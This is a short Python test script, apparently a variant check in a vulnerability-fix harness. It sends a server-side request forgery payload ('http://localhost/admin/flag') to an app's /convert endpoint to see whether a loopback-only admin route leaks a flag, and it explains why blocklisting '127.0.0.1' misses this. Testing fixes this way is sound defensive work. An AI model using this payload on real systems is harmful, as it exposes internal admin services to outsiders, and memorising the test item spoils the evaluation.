"""Variant (tag: ssrf): reach the loopback admin asset by HOSTNAME, not an IP literal.

Distinct bypass family: instead of the dotted-quad ``127.0.0.1``, the fetched URL names
``localhost``. The app's resolver maps it to the loopback address (``/etc/hosts``), so the
request still arrives from ``127.0.0.1`` and the ``remote_addr`` admin check passes. A naive
fix that blocklists the string ``127.0.0.1`` never sees this one, because the forbidden
address only appears after name resolution. The reference fix checks every RESOLVED address,
so it refuses this too.

Targets only ``argv[1]``. Never prints the flag value; prints a verdict word only.
"""
import os
import sys
import urllib.error
import urllib.parse
import urllib.request

base = sys.argv[1].rstrip("/")
flag = os.environ["ARES_RUN_FLAG"]

ssrf_url = "http://localhost/admin/flag"


def convert(url: str) -> tuple[int, str]:
    body = urllib.parse.urlencode({"url": url}).encode("utf-8")
    req = urllib.request.Request(base + "/convert", data=body, method="POST")
    try:
        resp = urllib.request.urlopen(req, timeout=20)
        return resp.getcode(), resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")


try:
    _code, text = convert(ssrf_url)
except Exception:
    print("inconclusive")
    sys.exit(2)

if flag in text:
    print("reproduced")
    sys.exit(0)
print("not_reproduced")
sys.exit(1)
